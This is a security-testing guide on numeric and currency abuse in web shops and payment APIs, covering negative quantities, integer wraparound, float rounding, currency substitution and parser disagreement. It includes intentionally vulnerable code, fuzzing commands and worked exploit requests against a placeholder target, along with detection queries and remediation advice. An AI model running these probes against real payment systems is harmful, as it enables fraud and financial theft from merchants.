# Numeric and Currency Abuse

Family C of the logic taxonomy in practice: the quantity, price and amount fields where a legal-looking number does something the developer never modelled, because nothing bounded its sign, nothing bounded its magnitude, money was stored in binary floating point, or two layers disagreed about what unit `100` was in.

> [!warning] Authorised use only
> Every probe in this note completes a real financial transaction — a real order, a real charge, a real refund, a real credit. There is no malformed payload to signal intent and nothing for a scanner to blame. Test only with written authorisation, prefer staging, use the smallest monetary values the system will accept, prove the flaw once rather than exhausting a voucher pool or a card limit, and agree in advance how the ledger entries you create will be reversed.

---

## Overview

"Numeric bug" is too coarse to be useful. Five distinct defects hide under it, they have five different tells, and — the reason the distinction matters — five different fixes. A developer who fixes the sign bug by adding `if ($qty < 1)` has done nothing about the rounding bug, and a developer who moves money to `DECIMAL` has done nothing about the currency bug.

| Sub-family | The broken assumption | Fastest probe | Primary CWE |
| --- | --- | --- | --- |
| **C1 — Sign** | "A quantity is positive" | `-1` in every quantity and amount | [CWE-1284](https://cwe.mitre.org/data/definitions/1284.html) |
| **C2 — Magnitude** | "Nobody orders two billion" | `2147483648`, `9007199254740993` | [CWE-190](https://cwe.mitre.org/data/definitions/190.html), [CWE-191](https://cwe.mitre.org/data/definitions/191.html) |
| **C3 — Precision and rounding** | "Money is a number" | `0.001`, `0.005`, many small orders | [CWE-1339](https://cwe.mitre.org/data/definitions/1339.html) |
| **C4 — Unit and currency** | "The amount means what I think it means" | Swap `currency` to a zero-decimal code | [CWE-1339](https://cwe.mitre.org/data/definitions/1339.html), [CWE-20](https://cwe.mitre.org/data/definitions/20.html) |
| **C5 — Cross-layer coercion** | "The validator and the database parse this the same way" | `"1e3"`, `" 12 "`, `"12abc"`, string vs JSON number | [CWE-681](https://cwe.mitre.org/data/definitions/681.html) |

[[Business-Logic-Flaw-Taxonomy]] introduces this family and places it among the other four; **this note owns the sub-families, the boundary corpus, and the arithmetic in each language and storage engine that makes them exploitable.** The timing variant — the same amount debited twice concurrently — is not a numeric bug at all and lives in [[Limit-Overrun-Races]].

---

## How It Works

### C1 — Sign: the missing lower bound

The developer wrote `quantity` and meant *a positive integer*. Type systems enforce "integer"; nothing enforced "positive".

```php
<?php
// VULNERABLE: an upper bound exists, a lower bound does not.
$qty = (int) $_POST['quantity'];
if ($qty > MAX_QTY) { throw new ValidationException('quantity too large'); }

$line = $qty * getPrice($_POST['sku']);   // qty = -3, price 19.99 -> -59.97
$cart->addLine($_POST['sku'], $qty, $line);
$cart->recalculateTotal();                // total falls by 59.97
```

A single negative line subtracts from the order total. Pair it with one legitimate item and you steer the total to any value you like: a small positive number that passes a `total > 0` check, exactly zero (many checkouts skip the payment step entirely at zero), or negative (a minority of payment integrations happily process a negative capture as a credit). The identical shape recurs wherever the domain assumes positivity — a negative transfer amount reverses the direction of a payment, a negative refund is a charge, negative loyalty points mint currency, a negative "days" on a subscription extension moves the expiry backwards past today, and negative stock adjustment on a seller portal creates inventory from nothing.

The subtle version is where the *sign is legal* but the *combination* is not: a returns flow accepts a negative quantity by design, but does not check that the negative quantity is less than or equal to what was actually purchased.

### C2 — Magnitude: silent wraparound and the storage-width gap

Each layer of the stack has a different integer width, and only some of them complain when you exceed it.

| Layer | Behaviour beyond the width | Notable |
| --- | --- | --- |
| Java `int` / `long` | Wraps silently ([JLS §15.18.2](https://docs.oracle.com/javase/specs/jls/se21/html/jls-15.html#jls-15.18.2)) | `Math.multiplyExact` throws `ArithmeticException`; `BigDecimal` cannot wrap |
| C# `int` | Wraps silently unless `checked` or `<CheckForOverflowUnderflow>` | `decimal` throws `OverflowException` |
| Go `int64` | Wraps silently; no runtime check | Detection must be manual |
| PHP `int` | **Promotes to `float`** — "an operation which results in a number beyond the bounds of the int type will return a float instead" ([PHP Manual](https://www.php.net/manual/en/language.types.integer.php)) | No wrap, but precision is now lost |
| JavaScript `Number` | No wrap; loses integer exactness past `Number.MAX_SAFE_INTEGER` (`9007199254740991`) | `9007199254740993 === 9007199254740992` is `true` |
| Python `int` | Arbitrary precision — never overflows | The *database column* still does |
| MySQL signed `INT` | Error in strict mode (default since 5.7.5); silently clamped otherwise | Range −2 147 483 648 … 2 147 483 647 |
| PostgreSQL `integer` | Always raises `numeric value out of range` | Safe by default |

The exploitable gap is almost never inside one layer — it is between two. Validating a quantity in 64-bit Python or Java and storing it in a MySQL signed `INT` leaves a boundary the validation never sees. In Java, the wrap turns a huge quantity into a negative total:

```java
// VULNERABLE: int arithmetic, silent wrap.
int quantity  = 2_147_483_647;          // passes "quantity > 0"
int unitPence = 1999;
int totalPence = quantity * unitPence;  // -> -1999, wrapped, still "> 0" is false
                                        // but a "total < creditLimit" check passes trivially

// SECURE: bound the input, then compute where wrapping is impossible.
if (quantity < 1 || quantity > MAX_QTY) throw new ValidationException("quantity");
BigDecimal total = unitPrice.multiply(BigDecimal.valueOf(quantity));
```

JSON adds its own boundary. [RFC 8259 §6](https://www.rfc-editor.org/rfc/rfc8259#section-6) is explicit that "this specification allows implementations to set limits on the range and precision of numbers accepted", and that only integers in `[-(2**53)+1, (2**53)-1]` are interoperable "in the sense that implementations will agree exactly on their numeric values". A gateway parsing `9007199254740993` in JavaScript and a backend parsing it in Java are permitted by the spec to disagree — and a disagreement between the layer that validates and the layer that charges is the whole bug.

### C3 — Precision and rounding: money is not a float

Binary floating point ([IEEE 754](https://standards.ieee.org/ieee/754/6210/) `binary64` — PHP's `float`, JavaScript's `Number`, Python's `float`, Java's `double`) cannot represent most decimal fractions exactly.

```python
# VULNERABLE: money in binary floating point.
0.1 + 0.2                    # -> 0.30000000000000004
19.99 * 3                    # -> 59.97000000000001
round(2.675, 2)              # -> 2.67, because 2.675 is stored as slightly less than 2.675

# SECURE: exact decimal arithmetic with an explicit, stated rounding rule.
from decimal import Decimal, ROUND_HALF_UP
(Decimal("19.99") * 3).quantize(Decimal("0.01"), rounding=ROUND_HALF_UP)   # Decimal('59.97')
```

Note that `decimal`'s *default* context rounding is `ROUND_HALF_EVEN` (banker's rounding), not half-up — so even a correct migration to `Decimal` changes the pennies unless the rounding mode is stated deliberately. That mismatch between the accountant's expectation and the library's default is a common source of the discrepancy that starts the investigation.

Wrongness becomes exploitability through four mechanisms:

- **Rounding direction.** Half-up applied per line, in the customer's favour, rewards splitting one order of thirty items into thirty orders of one. Each order rounds down by up to half a penny that the shop absorbs.
- **Sub-minor-unit amounts.** `0.001` accepted on input, rounded up when credited and down when debited. Individually a fraction of a penny; at volume it is the salami attack, and it is the one finding in this note with genuinely no visible symptom.
- **Per-line versus per-total rounding.** Tax computed and rounded on each line and then summed does not equal tax computed on the summed total. Whichever direction the difference falls, one side of the transaction is systematically favoured, and the attacker chooses their basket to maximise it.
- **Percentage compounding order.** A 10% discount then 20% tax is not 20% tax then 10% discount once each step rounds. Applications that let the client influence the order of operations — by the order coupons are applied, or by which of several endpoints recalculates the cart — hand the attacker the more favourable arrangement.

### C4 — Unit and currency confusion

Two amounts can be numerically identical and mean entirely different sums of money. The `amount` field carries a *number*; the *unit* lives somewhere else, and the two are rarely validated together.

**Minor units differ per currency.** ISO 4217 assigns each currency a minor-unit exponent: most are 2 (USD, GBP, EUR), several are 0 (JPY, KRW, VND, CLP, ISK, PYG, RWF, BIF, DJF, GNF, UGX), a group of Gulf and North African dinars are 3 (KWD, BHD, JOD, OMR, TND, IQD, LYD), and a couple of unit-of-account codes are 4 (CLF, UYW). Payment APIs take amounts in minor units for exactly this reason — the [Stripe currencies documentation](https://docs.stripe.com/currencies) states that "all API requests expect `amount` values in the currency's minor unit", so `1000` is 10 USD but `10` is 10 JPY. An application that stores "amount in pence" and passes it to a provider as "amount in minor units", while letting the client choose the currency at charge time, has a direct 100× lever.

Stripe's own documented special cases show how ragged reality is: "ISK transitioned to a zero-decimal currency, but backward compatibility requires you to represent it as a two-decimal value, where the decimal amount is always `00`", and the same for UGX; HUF and TWD are treated as zero-decimal *for payouts* but accept two-decimal charges. Every one of those is a place where two systems can hold different beliefs about the same integer.

**The currency is often bound too late.** The price is looked up in GBP at cart time and the currency is read from the request body at charge time. `{"amount":"100","currency":"JPY"}` against a £100 order settles roughly 100 yen. The variants worth trying: a currency the storefront does not offer but the payment integration accepts; a zero-decimal code against a two-decimal price; a three-decimal code against a two-decimal price (`KWD` — the extra digit may be silently truncated or silently multiplied); a lowercase or mixed-case code, which some validators reject and others normalise; and a code that is valid ISO 4217 but has an FX rate looked up from a stale or attacker-influenceable table.

**Non-currency units have the same bug**, and are tested less. Weight-based shipping in kilograms versus pounds, subscription duration in days versus months, data allowances in `GB` versus `GiB`, and any API that accepts both `amount_cents` and `amount` are all a unit field the server may not be cross-validating against the number.

### C5 — Cross-layer coercion

The last sub-family is the one that survives a code review, because the value looks valid everywhere you check it. Different parsers accept different strings as the same number.

```php
<?php
// PHP casts leading-numeric strings and yields 0 for the rest.
(int) "5txt";      // 5
(int) "before5";   // 0   <- a "required positive quantity" that becomes 0
(int) "1e3";       // 1000 on PHP 7+, where "1e3" is a numeric string
(float) "0x10";    // 0
```

```javascript
// JavaScript's two parsers disagree, and JSON is a third opinion.
parseInt("1e3")     // 1     -- stops at the 'e'
Number("1e3")       // 1000
Number(" 12 ")      // 12    -- whitespace is stripped
parseInt("012")     // 12
JSON.parse('{"q":1e3}').q   // 1000
```

The exploit shape is a **disagreement between the validating layer and the acting layer**: a Node gateway validates `Number(req.body.quantity) <= 10` on the string `"1e1"` (10, passes) and forwards the raw string to a PHP service where `(int) "1e1"` is also 10 — fine — but forwards `"1e309"` where the Node side sees `Infinity` (fails a `> MAX` check only if that check exists) and the PHP side sees `INF`, and `INF` compared against a maximum with `<` behaves in ways nobody tested. The systematic version of the probe is simply to send **every value both as a JSON string and as a JSON number**, because the string path and the number path in almost every stack are different code.

---

## Finding It

### Step 1 — Inventory every numeric field, including the ones the UI does not render

The candidates are broader than "price": quantity, amount, price, subtotal, total, tax, shipping, discount, `points`, `credits`, `balance`, `limit`, `quota`, `seats`, `days`, `duration`, `weight`, `rate`, `page_size`, `offset`, `version`, and every `*_id` that arithmetic touches. Recover the ones the form does not show:

```bash
# Parameters the endpoint honours but the UI never sends.
arjun -u https://target.example.com/api/cart/add -m JSON \
      --headers "Cookie: session=REDACTED" -t 5 --stable -oT /tmp/cart-params.txt

# Currency codes, price fields and unit names hard-coded in the front-end bundle.
curl -sS https://target.example.com/static/app.js \
  | grep -oE '"(amount|price|total|currency|qty|quantity|unit)_?[a-z_]*"' | sort -u
```

See [[Analyzing-JavaScript-Files]] for the wider bundle-mining method and [[Identify-Application-Entry-Points]] for the surface map.

### Step 2 — Sweep the boundary corpus

Send each value into each field, **as a JSON string and as a JSON number**, and record status, response length and — critically — the resulting stored state.

| Value | Targets |
| --- | --- |
| `0` | Divide-by-zero, free-item paths, "at least one" rules |
| `-1`, `-0`, `-0.01` | C1 sign |
| `2147483647`, `2147483648`, `4294967295`, `4294967296` | 32-bit signed and unsigned boundaries in a downstream column |
| `9223372036854775807`, `9223372036854775808` | 64-bit signed boundary |
| `9007199254740991`, `9007199254740993` | JavaScript integer-exactness boundary (RFC 8259 interop range) |
| `0.001`, `0.005`, `0.0000001` | C3 sub-minor unit and rounding direction |
| `1e3`, `1e309`, `-1e309` | C5 parser disagreement, overflow to `Infinity` |
| `NaN`, `Infinity`, `null`, `""`, `" 1 "`, `"1,000"`, `"0x10"`, `"١٢"` | C5 coercion; the last is Arabic-Indic digits, which some `int()` implementations accept |
| `1.0000000000000002` | Float round-trip through a JSON boundary |

```bash
# Sweep one field, comparing response LENGTH -- the status is usually 200 throughout.
for v in 0 -1 2147483648 9007199254740993 0.001 1e309 NaN; do
  printf '%-20s ' "$v"
  curl -sS --http2 -o /dev/null -X POST \
    -H 'Content-Type: application/json' -H 'Cookie: session=REDACTED' \
    -d "{\"sku\":\"WIDGET-01\",\"quantity\":$v}" \
    -w '%{http_code} %{size_download} %{time_total}\n' \
    https://target.example.com/api/cart/add
done
```

`ffuf` does the same across a wordlist of the corpus with `-mode clusterbomb` when two fields interact (quantity against price, amount against currency):

```bash
printf '%s\n' 0 -1 -3 2147483648 9007199254740993 0.001 1e309 > /tmp/nums.txt
printf '%s\n' GBP JPY KWD USD gbp XXX > /tmp/ccy.txt
ffuf -u https://target.example.com/api/payments/charge -X POST \
     -H 'Content-Type: application/json' -H 'Cookie: session=REDACTED' \
     -d '{"order_id":"ORD-4471","amount":"AMT","currency":"CCY"}' \
     -w /tmp/nums.txt:AMT -w /tmp/ccy.txt:CCY -mode clusterbomb \
     -mc all -fr 'validation failed' -t 5
```

> [!important] Read the state, not the response
> The single most common way to miss this whole family is to grade on the HTTP response. Applications routinely return a generic validation error and commit the effect anyway, or accept the value silently and only reveal it two steps later at the payment page. After every probe, reload the cart, re-read the balance, re-fetch the order and check the confirmation email. A `400` with a corrupted cart behind it is still a finding.

### Step 3 — Test the arithmetic, not just the field

Some of this family only appears in a *sequence* of legal values. Three probes that no single-field fuzz will find:

1. **Split the order.** Buy 30 units in one order, then the same 30 as thirty single-unit orders, and compare the totals. Any difference is a per-line rounding bug (C3), and its sign tells you which party it favours.
2. **Reorder the operations.** Apply a coupon before adding an item, then after; apply two coupons in each order; change the shipping option after tax was computed. See [[Flow-Order-Bypass]] for the general shape and [[Coupon-and-Discount-Stacking]] for the coupon-specific case.
3. **Change the currency mid-flow.** Create the order in one currency, then charge in another; or change the account's display currency between cart and confirm, which is a stale-validation case as much as a numeric one.

---

## Exploitation

### C1 — Steering the total with a negative line

```http
POST /api/cart/add HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/json
Content-Length: 40

{"sku":"WIDGET-01","quantity":-3}
```

```http
HTTP/2 200
Content-Type: application/json

{"cart_id":"CART-8812","lines":[{"sku":"WIDGET-01","quantity":-3,"line_total":"-59.97"}],"total":"-59.97"}
```

The negative line was accepted. Now add the item you actually want and confirm the total absorbs it:

```http
POST /api/cart/add HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/json
Content-Length: 39

{"sku":"LAPTOP-14","quantity":1}
```

```http
HTTP/2 200
Content-Type: application/json

{"cart_id":"CART-8812","lines":[{"sku":"WIDGET-01","quantity":-3,"line_total":"-59.97"},
{"sku":"LAPTOP-14","quantity":1,"line_total":"899.00"}],"total":"839.03"}
```

Escalate by tuning the negative quantity until the total reaches a threshold that changes behaviour — free shipping, a zero-total path that skips payment, or a negative total that the provider processes as a credit. Report the *lowest* quantity that demonstrates the outcome; a proof that takes the total to `0.01` is far more persuasive and far less destructive than one that mints a refund.

### C2 — Wrapping the total

```http
POST /api/cart/add HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/json
Content-Length: 49

{"sku":"WIDGET-01","quantity":2147483648}
```

Three outcomes worth distinguishing, because they are three different findings:

- **`500` with a stack trace** — the column rejected it, but the error leaked internals; pair with [[Debug-and-Error-Leakage]].
- **`200` with `quantity: -2147483648`** — a 32-bit signed column silently took the wrap. The sign bug is now reachable without ever sending a negative number, which defeats a validator that only checks for `-`.
- **`200` with a plausible small total** — an intermediate `int` multiplication wrapped. Check the order record and the payment authorisation amount, not the cart page.

### C3 — Sub-minor-unit skimming

```http
POST /api/wallet/topup HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/json
Content-Length: 42

{"amount":"10.004","currency":"GBP"}
```

If the wallet credits `10.01` and the card is charged `10.00`, each top-up mints a penny. Prove it once with a single transaction and a before/after balance read — do **not** demonstrate it at volume, which is both the actual fraud and needlessly destructive. The mirrored case is a withdrawal of `0.004` that debits `0.00` and credits the destination `0.01`.

### C4 — Currency substitution

```http
POST /api/payments/charge HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/json
Content-Length: 62

{"order_id":"ORD-4471","amount":"100.00","currency":"JPY"}
```

```http
HTTP/2 200
Content-Type: application/json

{"charge_id":"ch_1P8x","status":"succeeded","amount":100,"currency":"jpy","order_id":"ORD-4471"}
```

The order was priced at £100 and settled for 100 yen, because the amount was passed straight through as minor units and the currency was read from the request rather than from the order. Note the response echoes `"amount":100` — in JPY minor units, that *is* 100 yen; the same integer in GBP would have been £1. Reading the provider's number without reading its currency is exactly the confusion being exploited.

Variants, each a separate test: `KWD` (three minor units) against a two-decimal price; a currency the storefront does not sell in but the integration accepts; `"currency":"gbp"` versus `"GBP"` against a case-sensitive allow-list; and changing the currency on an order *after* the price was fixed.

### C5 — Parser disagreement across a gateway

```http
POST /api/cart/add HTTP/2
Host: target.example.com
Cookie: session=REDACTED
Content-Type: application/json
Content-Length: 42

{"sku":"WIDGET-01","quantity":"1e3"}
```

Send the same field three ways and compare the stored quantity: as the JSON number `1000`, as the string `"1000"`, and as the string `"1e3"`. If `"1e3"` is stored as `1000` while a `quantity <= 10` validator saw `1`, the validating layer and the acting layer are using different parsers, and the maximum is decorative. `" 10 "`, `"10\0"`, `"+10"` and `"10.0"` all probe the same seam.

---

## Impact

| Aspect | Detail |
| --- | --- |
| Integrity | High — the application's own arithmetic invariants (total equals sum of lines, balance never negative, quantity is positive) become false in stored data |
| Financial | The headline impact: goods obtained free or near-free, credits minted, refunds exceeding charges, systematic skimming at volume |
| Availability | Secondary — a wrapped or `Infinity` value can crash a downstream service or a reporting job that has no error path for it |
| Detectability by the victim | Often very low for C3; a fraction-of-a-penny discrepancy hides inside normal reconciliation noise for months |
| Severity range | Informational (a rounding discrepancy with no attacker-controlled direction) to Critical (arbitrary free purchase, mintable store credit) |
| Primary CWEs | [CWE-1284](https://cwe.mitre.org/data/definitions/1284.html), [CWE-190](https://cwe.mitre.org/data/definitions/190.html), [CWE-191](https://cwe.mitre.org/data/definitions/191.html), [CWE-681](https://cwe.mitre.org/data/definitions/681.html), [CWE-1339](https://cwe.mitre.org/data/definitions/1339.html) |
| OWASP WSTG | WSTG-BUSL-01 (business-logic data validation), WSTG-BUSL-10 (payment functionality; v5.0-dev) |

> [!note] Writing it up so it survives triage
> "Integer handling weakness in the quantity parameter" gets deprioritised. "A customer can obtain any order for £0.01 using three requests, shown below, with no invalid input at any point" does not. Lead with the business outcome, give the minimal request sequence, and state the money.

---

## Detection

> [!important] This class is not detected by security telemetry
> There is no malformed request, no injected metacharacter, no anomalous header and no signature. A WAF sees `quantity=-3` as a well-formed integer in a well-formed JSON body, because that is exactly what it is. **Detection for numeric abuse is a data-integrity and business-metrics discipline, not a security-monitoring one** — the signal lives in the finance team's reconciliation, not in the SIEM. Build it as continuously-evaluated assertions over the data and route the alerts to whoever owns the ledger as well as to whoever owns the SOC.

### Data-integrity invariants — the primary control

```sql
-- C1: quantities and line totals that cannot legally exist.
SELECT id, order_id, sku, quantity, line_total
  FROM order_line
 WHERE quantity < 1 OR quantity > 1000 OR line_total < 0;

-- C1/C2: the order total must equal the sum of its lines, exactly.
SELECT o.id, o.total, SUM(l.line_total) AS computed
  FROM orders o JOIN order_line l ON l.order_id = o.id
 GROUP BY o.id, o.total
HAVING o.total <> SUM(l.line_total);

-- C3: any amount more precise than the currency's minor unit.
SELECT id, amount, currency
  FROM payment
 WHERE (currency IN ('GBP','USD','EUR') AND amount <> ROUND(amount, 2))
    OR (currency IN ('JPY','KRW','VND')  AND amount <> ROUND(amount, 0))
    OR (currency IN ('KWD','BHD','OMR')  AND amount <> ROUND(amount, 3));

-- C4: an order whose charge currency is not the currency it was priced in.
SELECT o.id, o.currency AS priced_in, p.currency AS charged_in, o.total, p.amount
  FROM orders o JOIN payment p ON p.order_id = o.id
 WHERE p.currency <> o.currency;

-- Refunds must never exceed the captured amount for an order.
SELECT order_id, SUM(CASE WHEN kind='capture' THEN amount ELSE 0 END) AS captured,
                 SUM(CASE WHEN kind='refund'  THEN amount ELSE 0 END) AS refunded
  FROM ledger GROUP BY order_id
HAVING SUM(CASE WHEN kind='refund' THEN amount ELSE 0 END)
     > SUM(CASE WHEN kind='capture' THEN amount ELSE 0 END);
```

The general principle: a **double-entry ledger that must balance to zero** catches every member of this family at once, whichever mechanism produced the imbalance, and catches ones nobody has named yet. If the application does not have one, that is itself the finding to write up.

### Business metrics as the tripwire

The metrics that reveal numeric abuse are the ones the business already watches, cut in ways it usually does not:

- **Average order value distribution**, not the mean — a cluster of orders at or just above `0.00` is the C1 tell, and a mean hides it.
- **Discount as a percentage of gross merchandise value**, per hour rather than per month. Skimming shows as a slow drift; a sign bug shows as a step change.
- **Margin per SKU** against the expected margin. The tell for C3 is a persistent sub-penny bias in one direction that never reverses; genuine rounding noise is symmetric.
- **Count of zero-value and negative-value transactions** as an explicit series with an alert threshold of "any".
- **Payment-provider settlement versus expected settlement**, reconciled daily and per currency. C4 is invisible in your own database — both sides record `100` — and visible immediately in the settlement report.
- **Store-credit and loyalty-point float**: the total outstanding balance across all users should only change by amounts you can attribute to a known issuance event.

### Application-level signals

Log and alert on every *rejected* numeric value rather than discarding it — a validator quietly returning `400` to a sweep of `-1`, `2147483648`, `1e309` in the same second is an attack in progress, and it is the only request-shaped signal this family produces. Log the parsed value alongside the raw string so a cross-layer coercion is visible after the fact. Record the currency on every monetary log line; an amount without a currency is not a number you can reconcile.

### What does not work

Scanners have no signature. Input-validation code review finds C1 and misses C3 and C4 entirely, because the code is *correct at every line* and wrong only in the unit or the rounding rule. Unit tests written by the same developer test the same assumption. And a `min`/`max` in an OpenAPI schema or an HTML form is enforcement only if something server-side reads it — see [[Client-Enforced-Constraint-Bypass]].

---

## Remediation

### 1. Represent money correctly

Store and compute money as **integer minor units** or as an exact decimal type — `DECIMAL`/`NUMERIC` in SQL, `BigDecimal` in Java, `decimal` in C#, `Decimal` in Python, a minor-unit `bigint` in Go and JavaScript. Never `float`, `double`, `REAL` or a JavaScript `Number` holding pounds. If the codebase already uses floats, the migration is not "add rounding" — it is a type change, and the rounding is the second step.

### 2. Bound every numeric input server-side, matching the storage width

```php
<?php
// Bound BEFORE any arithmetic, and against the narrowest width in the whole path.
if (!is_int($qty) && !ctype_digit((string) $qty)) {
    throw new ValidationException('quantity must be an integer');
}
$qty = (int) $qty;
if ($qty < 1 || $qty > self::MAX_QTY) {          // MAX_QTY <= the column's width
    throw new ValidationException('quantity out of range');
}
```

Reject rather than clamp: silently coercing `-3` to `1` hides the attack and destroys the detection signal. Enforce the same bounds at the database with `CHECK` constraints so a future code path that forgets cannot break the invariant:

```sql
ALTER TABLE order_line ADD CONSTRAINT ck_qty_positive CHECK (quantity BETWEEN 1 AND 1000);
ALTER TABLE order_line ADD CONSTRAINT ck_line_nonneg  CHECK (line_total >= 0);
ALTER TABLE wallet     ADD CONSTRAINT ck_bal_nonneg   CHECK (balance >= 0);
```

### 3. Use arithmetic that cannot silently wrap

`Math.addExact`/`multiplyExact` in Java, `checked` blocks (or `<CheckForOverflowUnderflow>true</CheckForOverflowUnderflow>`) in C#, `BigDecimal`/`decimal`/`Decimal` for anything monetary. Run MySQL in strict mode — the default since 5.7.5 — so an out-of-range column value is an error and not a silent clamp.

### 4. One rounding rule, in one place, applied once

Decide the rule (half-up, half-even, always-toward-the-house) with the finance owner, write it down, implement it in a single function, and call that function nowhere except the one point where the amount becomes final. Round at the total, not per line, unless tax law requires otherwise — and if it does, document which and test it. State the rounding mode explicitly even when using an exact decimal type, because the library default may not be the business default.

### 5. Bind the currency to the object, not to the request

The currency belongs to the order from the moment the order is created, and the charge reads it from the order. A `currency` field in a charge request is either absent or validated for **equality** with the stored one — never used as the source of truth. Reject any amount with more precision than the currency's ISO 4217 minor unit, and convert to the provider's minor units in exactly one adapter that knows the exponent table, so the zero-decimal and three-decimal cases live in one tested place. Never recompute an FX conversion at charge time from a rate the client can influence or that has drifted since the price was quoted.

### 6. Test the arithmetic like a hostile party wrote it

Property-based tests are unusually effective here: assert that the order total always equals the sum of its lines for randomly generated baskets, that splitting an order never changes the total, that no sequence of legal operations makes a balance negative, and that a round-trip through the payment adapter preserves the amount for a zero-decimal, a two-decimal and a three-decimal currency. Add the boundary corpus from **Finding It** as fixtures. See [[Source-Code-Review-Methodology]] for slotting an invariant pass alongside the taint pass.

### Fix the data as well as the code

A patch stops new abuse; it does not reverse what has already been committed. Any remediation plan needs a reconciliation pass over historical orders, balances and ledger entries, and a decision — taken by the business, not by engineering — about which historical discrepancies get corrected and which get written off.

---

## References

- [OWASP WSTG — 4.10.1 Test Business Logic Data Validation (WSTG-BUSL-01)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/01-Test_Business_Logic_Data_Validation)
- [OWASP WSTG — 4.10.10 Test Payment Functionality (WSTG-BUSL-10, v5.0-dev)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/10-Test-Payment-Functionality)
- [PortSwigger Web Security Academy — Business logic vulnerabilities](https://portswigger.net/web-security/logic-flaws)
- [CWE-1284 — Improper Validation of Specified Quantity in Input](https://cwe.mitre.org/data/definitions/1284.html)
- [CWE-190 — Integer Overflow or Wraparound](https://cwe.mitre.org/data/definitions/190.html)
- [CWE-191 — Integer Underflow (Wrap or Wraparound)](https://cwe.mitre.org/data/definitions/191.html)
- [CWE-681 — Incorrect Conversion between Numeric Types](https://cwe.mitre.org/data/definitions/681.html)
- [CWE-1339 — Insufficient Precision or Accuracy of a Real Number](https://cwe.mitre.org/data/definitions/1339.html)
- [RFC 8259 §6 — The JavaScript Object Notation (JSON) Data Interchange Format: Numbers (IETF)](https://www.rfc-editor.org/rfc/rfc8259#section-6)
- [IEEE 754-2019 — Standard for Floating-Point Arithmetic](https://standards.ieee.org/ieee/754/6210/)
- [PHP Manual — Integers: overflow behaviour and platform width](https://www.php.net/manual/en/language.types.integer.php)
- [Python documentation — `decimal`: rounding modes and context](https://docs.python.org/3/library/decimal.html)
- [Java Language Specification §15.18.2 — Additive operators for numeric types](https://docs.oracle.com/javase/specs/jls/se21/html/jls-15.html#jls-15.18.2)
- [MySQL 8.0 Reference Manual — Out-of-Range and Overflow Handling](https://dev.mysql.com/doc/refman/8.0/en/out-of-range-and-overflow.html)
- [Stripe documentation — Supported currencies, minor units and zero-decimal currencies](https://docs.stripe.com/currencies)

---

## Related

- [[Business-Logic-Flaw-Taxonomy]] — the five-family model this note expands; read it for the rule-ledger method that finds these fields in the first place.
- [[Trust-Boundary-Confusion]] — the sibling flaw where the *price* itself came back from the client, rather than the quantity being out of range.
- [[Client-Enforced-Constraint-Bypass]] — where the `min`, `max` and `step` on the numeric field turn out to be the only enforcement.
- [[Coupon-and-Discount-Stacking]] — discount arithmetic, where rounding order and stacking combine with this family.
- [[Flow-Order-Bypass]] — recalculating a total after the step that validated it, the stale-arithmetic variant.
- [[Limit-Overrun-Races]] — the same amount debited twice concurrently; a timing bug, not a numeric one, and fixed differently.
- [[Mass-Action-Abuse]] — batch endpoints that multiply a numeric flaw by the batch size in a single request.
- [[Business-Logic-Vulnerabilities]] — the introductory overview of logic flaws, filed under Access Control Testing.
- [[Source-Code-Review-Methodology]] — adding an arithmetic-and-invariant pass to a review that would otherwise only chase sinks.
- [[Analyzing-JavaScript-Files]] — mining the front-end bundle for price fields, currency lists and unit names the API accepts.
- [[Debug-and-Error-Leakage]] — the stack traces that an out-of-range value tends to produce, and what they give away.
